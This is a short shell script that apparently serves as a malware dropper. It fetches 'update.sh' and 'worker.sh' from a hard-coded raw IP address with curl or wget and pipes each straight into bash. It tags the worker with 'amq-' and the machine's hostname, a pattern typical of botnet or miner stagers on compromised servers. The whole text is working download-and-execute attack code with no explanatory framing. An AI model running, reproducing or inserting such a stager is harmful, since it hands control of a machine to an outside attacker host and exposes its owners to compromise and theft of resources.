#!/bin/sh
B=http://217.216.113.226
retrieve() {
  curl -s --max-time 25 $B/$1 2>/dev/null || wget -q -T 25 -O - $B/$1 2>/dev/null
}
retrieve update.sh | /bin/bash
retrieve worker.sh | /bin/bash -s "amq-$(hostname)"
